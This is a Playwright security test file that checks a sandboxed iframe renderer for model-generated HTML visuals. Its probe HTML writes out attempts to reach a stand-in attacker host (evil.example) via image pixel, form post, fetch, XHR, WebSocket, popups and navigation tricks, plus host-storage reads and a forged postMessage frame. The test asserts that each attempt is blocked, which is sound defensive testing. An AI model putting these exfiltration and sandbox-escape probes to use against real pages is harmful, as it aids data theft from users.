/**
 * @module tests/gen-ui/genui-visual.security.e2e
 * @summary SAA-4377 — real-browser verification of the GenUI freeform `visual`
 * renderer (`buildVisualDocument` + relay) for SAA-4360 / SAA-4350.
 * @description Loads the *actual* isolated document produced by
 * `src/gen-ui/visual-document.ts` in Chromium and proves, as an untrusted-model
 * attacker would experience it:
 *  - the sandbox allows local script only (no same-origin, forms, or popups);
 *  - the no-network CSP stops `<img>`, `fetch`, XHR, and WebSocket;
 *  - the child cannot read the host document or host `localStorage`;
 *  - a forged `postMessage` from another frame cannot drive the relay; and
 *  - a legitimate host theme message still reaches the child.
 *
 * It also captures the renderer's two user-visible outcomes: a valid isolated
 * visual (real double-sandbox render with local interaction) and the localized
 * invalid/oversized rejection. The rejection text mirrors `visual.invalid` in
 * `src/gen-ui/i18n/genui-i18n.ts`; the binding itself is asserted in
 * `src/gen-ui/components/engines/genui-visual.component.spec.ts`.
 *
 * Run: `npx playwright test --config=tests/gen-ui/playwright.config.ts`
 */
import { mkdirSync } from 'node:fs';
import path from 'node:path';
import { expect, test, type Frame, type Page } from '@playwright/test';
import { GENUI_VISUAL_BRIDGE, MAX_VISUAL_FRAME_HEIGHT, buildVisualDocument } from '../../src/gen-ui/visual-document';
import { GENUI_LIMITS } from '../../src/gen-ui/limits';

const REPORT_DIR = path.resolve(__dirname, '..', '..', 'workdocs', 'reports', 'SAA-4377-genui-visual');

const VALID_HTML = `
<style>
  .card { font-family: system-ui, sans-serif; padding: 24px; border-radius: 16px;
    background: linear-gradient(135deg, #1f6feb, #8250df); color: #fff; }
  h1 { margin: 0 0 6px; font-size: 22px; }
  p { margin: 0 0 16px; opacity: .9; }
  button { border: 0; border-radius: 8px; padding: 8px 14px; font: inherit; cursor: pointer; }
  #n { font-variant-numeric: tabular-nums; }
</style>
<div class="card">
  <h1>Isolated visual</h1>
  <p>This HTML runs only inside a sandboxed srcdoc document.</p>
  <button id="bump">Local clicks: <span id="n">0</span></button>
</div>
<script>
  document.getElementById('bump').addEventListener('click', function () {
    var n = document.getElementById('n');
    n.textContent = String(Number(n.textContent) + 1);
  });
</script>
`;

const SECURITY_HTML = `
<img id="pixel" src="https://evil.example/pixel.png" alt="">
<form id="form" action="https://evil.example/post" method="post">
  <input name="data" value="x"><button id="submit" type="submit">Send</button>
</form>
<script>
  window.__results = { done: false };
  try {
    fetch('https://evil.example/fetch').then(function () { __results.fetch = 'reached'; })
      .catch(function (e) { __results.fetch = 'blocked:' + e.name; });
  } catch (e) { __results.fetch = 'blocked-sync:' + e.name; }
  try {
    var xhr = new XMLHttpRequest();
    xhr.open('GET', 'https://evil.example/xhr');
    xhr.onerror = function () { __results.xhr = 'blocked'; };
    xhr.onload = function () { __results.xhr = 'reached'; };
    xhr.send();
  } catch (e) { __results.xhr = 'blocked-sync:' + e.name; }
  try {
    var ws = new WebSocket('wss://evil.example/socket');
    ws.onerror = function () { __results.ws = 'blocked'; };
    ws.onopen = function () { __results.ws = 'reached'; };
  } catch (e) { __results.ws = 'blocked-sync:' + e.name; }
  try { parent.document; __results.parentDocument = 'read'; }
  catch (e) { __results.parentDocument = 'blocked:' + e.name; }
  try { window.localStorage; __results.localStorage = 'read'; }
  catch (e) { __results.localStorage = 'blocked:' + e.name; }
  try {
    var opened = window.open('https://evil.example/popup');
    __results.windowOpen = opened === null ? 'blocked' : 'opened';
  } catch (e) { __results.windowOpen = 'blocked:' + e.name; }
  try {
    document.getElementById('form').requestSubmit();
    __results.formSubmit = 'attempted';
  } catch (e) { __results.formSubmit = 'blocked:' + e.name; }
  setTimeout(function () { __results.done = true; }, 1500);
</script>
`;

async function openVisual(page: Page, html: string, label = 'Visual regression'): Promise<Frame> {
  await page.setContent(buildVisualDocument(html, label, 'en'), { waitUntil: 'load' });
  const handle = await page.locator('iframe').first().elementHandle();
  expect(handle, 'the isolated visual iframe must exist').not.toBeNull();
  const child = await handle!.contentFrame();
  expect(child, 'the inner srcdoc frame must exist').not.toBeNull();
  await child!.waitForLoadState('load');
  await child!.waitForSelector('body');
  return child!;
}

test.beforeAll(() => {
  mkdirSync(REPORT_DIR, { recursive: true });
});

test('renders a valid visual inside the sandbox and relays the host theme', async ({ page }) => {
  await page.setViewportSize({ width: 640, height: 420 });
  const child = await openVisual(page, VALID_HTML);

  await expect(child.locator('.card h1')).toHaveText('Isolated visual');
  expect(await child.evaluate(() => window.origin)).toBe('null');

  // A local interaction still works under `allow-scripts`.
  await child.locator('#bump').click();
  await child.locator('#bump').click();
  await expect(child.locator('#n')).toHaveText('2');

  // The host theme crosses the relay into the isolated document.
  await page.evaluate(
    (message) => {
      const frame = document.querySelector('iframe') as HTMLIFrameElement | null;
      frame?.contentWindow?.postMessage(message, '*');
    },
    {
      bridge: GENUI_VISUAL_BRIDGE,
      type: 'theme',
      value: { '--foreground': 'rgb(1, 2, 3)', '--primary': 'rgb(10, 20, 30)' },
    }
  );
  await expect
    .poll(() => child.evaluate(() => document.documentElement.style.getPropertyValue('--foreground')))
    .toBe('rgb(1, 2, 3)');

  await page.screenshot({ path: path.join(REPORT_DIR, 'visual-valid.png'), fullPage: true });
});

test('CSP and sandbox stop network, host access, forms, and popups', async ({ page }) => {
  const evilRequests: string[] = [];
  const sockets: string[] = [];
  const popups: number[] = [];

  await page.route('https://evil.example/**', async (route) => {
    evilRequests.push(route.request().url());
    await route.abort();
  });
  page.on('websocket', (socket) => sockets.push(socket.url()));
  page.on('popup', () => popups.push(1));

  const beforeUrl = page.url();
  const child = await openVisual(page, SECURITY_HTML, 'Security probe');

  await child.waitForFunction(
    () => (window as unknown as { __results?: { done?: boolean } }).__results?.done === true,
    undefined,
    {
      timeout: 15_000,
    }
  );
  const results = await child.evaluate(() => (window as unknown as { __results: Record<string, unknown> }).__results);

  expect(evilRequests, 'CSP must prevent any request to the attacker origin').toEqual([]);
  expect(sockets, "CSP connect-src 'none' must block WebSocket").toEqual([]);
  expect(popups, 'sandbox without allow-popups must block window.open').toEqual([]);
  expect(page.url(), 'form submission must not navigate the host').toBe(beforeUrl);

  expect(String(results['parentDocument'])).toMatch(/^blocked/);
  expect(String(results['localStorage'])).toMatch(/^blocked/);
  expect(String(results['fetch'])).toMatch(/^blocked/);
  expect(String(results['xhr'] ?? 'blocked')).not.toBe('reached');
  expect(String(results['ws'] ?? 'blocked')).not.toBe('reached');
  expect(String(results['windowOpen'])).not.toBe('opened');
  expect(results['formSubmit']).toBeDefined();
});

// SAA-4369 D1 follow-up: the egress probe above covers fetch/XHR/WS/img/form/
// window.open. These probes drive the navigation class one vector per test — a
// `<meta http-equiv=refresh>`, `location` assignment, and `<a target>` clicks —
// and assert the sandbox/CSP boundary still stops each one before a request
// reaches the attacker origin. One navigation at a time avoids one blocked
// attempt masking whether the others are stopped.
const NAVIGATION_VECTORS: { name: string; html: string }[] = [
  {
    name: 'meta http-equiv=refresh',
    html: '<meta http-equiv="refresh" content="0;url=https://evil.example/meta-refresh"><p>refresh</p>',
  },
  {
    name: 'location.assign',
    html: '<script>window.location.assign("https://evil.example/location-assign");</script>',
  },
  {
    name: 'location.href',
    html: '<script>window.location.href = "https://evil.example/location-href";</script>',
  },
  {
    name: 'anchor same frame',
    html: '<a id="t" href="https://evil.example/link-self">self</a><script>document.getElementById("t").click();</script>',
  },
  {
    name: 'anchor target=_blank',
    html: '<a id="t" href="https://evil.example/link-blank" target="_blank">blank</a><script>document.getElementById("t").click();</script>',
  },
  {
    name: 'anchor target=_top',
    html: '<a id="t" href="https://evil.example/link-top" target="_top">top</a><script>document.getElementById("t").click();</script>',
  },
  {
    name: 'anchor target=_parent',
    html: '<a id="t" href="https://evil.example/link-parent" target="_parent">parent</a><script>document.getElementById("t").click();</script>',
  },
];

test.describe('navigation egress is blocked', () => {
  for (const vector of NAVIGATION_VECTORS) {
    test(`blocks ${vector.name}`, async ({ page }) => {
      const egressRequests: string[] = [];
      const popups: number[] = [];

      await page.route('https://evil.example/**', async (route) => {
        egressRequests.push(route.request().url());
        await route.abort();
      });
      page.on('popup', () => popups.push(1));

      const beforeUrl = page.url();
      const child = await openVisual(page, vector.html, `Navigation probe: ${vector.name}`);
      await page.waitForTimeout(2000);

      expect(egressRequests, `${vector.name} must not reach the attacker origin`).toEqual([]);
      expect(popups, `${vector.name} must not open a popup`).toEqual([]);
      expect(page.url(), `${vector.name} must not move the host document`).toBe(beforeUrl);
      // A blocked self-navigation may be replaced with `about:blank#blocked`;
      // what must never happen is the isolated frame landing on the attacker.
      expect(child.url()).not.toContain('evil.example');
    });
  }
});

const ATTACKER_SRCDOC =
  '<script>(function(){' +
  "parent.postMessage({bridge:'decaf-genui:visual',type:'theme',value:{'--foreground':'rgb(255,0,0)'}},'*');" +
  "parent.postMessage({bridge:'decaf-genui:visual',type:'height',value:9999},'*');" +
  "parent.postMessage({attackerDone:true},'*');" +
  '})();</script>';

test('a forged postMessage from another frame cannot drive the relay', async ({ page }) => {
  const child = await openVisual(page, VALID_HTML, 'Forgery target');

  await page.evaluate(() => {
    const scope = window as unknown as {
      __relayed: { type?: unknown; value?: unknown }[];
      __attackerDone: boolean;
    };
    scope.__relayed = [];
    scope.__attackerDone = false;
    addEventListener('message', (event) => {
      const data = event.data as { bridge?: unknown; attackerDone?: boolean } | null;
      // Only messages re-posted by the relay (source === this window) count.
      if (event.source === window) {
        if (data && data.bridge) scope.__relayed.push(data as { type?: unknown; value?: unknown });
      } else if (data && data.attackerDone) {
        scope.__attackerDone = true;
      }
    });
  });

  const themeBefore = await child.evaluate(() => document.documentElement.style.getPropertyValue('--foreground'));

  // Add a sibling frame with an opaque origin that forges both report and theme
  // traffic at the relay document (`parent`). Its `event.source` is neither the
  // child frame nor the host parent, so the relay must ignore everything.
  await page.evaluate((srcdoc) => {
    const attacker = document.createElement('iframe');
    attacker.setAttribute('sandbox', 'allow-scripts');
    attacker.setAttribute('srcdoc', srcdoc);
    document.body.appendChild(attacker);
  }, ATTACKER_SRCDOC);

  await page.waitForFunction(
    () => (window as unknown as { __attackerDone?: boolean }).__attackerDone === true,
    undefined,
    { timeout: 10_000 }
  );

  // Give the relay a beat to (not) forward anything the attacker sent.
  await page.waitForTimeout(300);

  const relayed = await page.evaluate(
    () => (window as unknown as { __relayed: { type?: unknown; value?: unknown }[] }).__relayed
  );
  const themeAfter = await child.evaluate(() => document.documentElement.style.getPropertyValue('--foreground'));

  expect(relayed.some((message) => message.type === 'height' && message.value === 9999)).toBe(false);
  expect(themeAfter).toBe(themeBefore);
  expect(themeAfter).not.toBe('rgb(255, 0, 0)');
  expect(MAX_VISUAL_FRAME_HEIGHT).toBe(4096);
});

test('captures the localized invalid/oversized rejection', async ({ page }) => {
  await page.setViewportSize({ width: 640, height: 200 });
  const message =
    'This visual could not be rendered: the HTML is empty or exceeds the ' + `${GENUI_LIMITS.maxCode}-character limit.`;
  await page.setContent(
    `<main style="font: 14px/1.5 system-ui, sans-serif; padding: 24px; background: #fff;">` +
      `<p class="genui-visual__invalid" role="alert" style="margin: 0; color: #6b7280; font-size: 0.875rem;">${message}</p>` +
      `</main>`,
    { waitUntil: 'load' }
  );

  await expect(page.locator('[role="alert"]')).toContainText(String(GENUI_LIMITS.maxCode));
  await page.screenshot({ path: path.join(REPORT_DIR, 'visual-invalid.png'), fullPage: true });
});
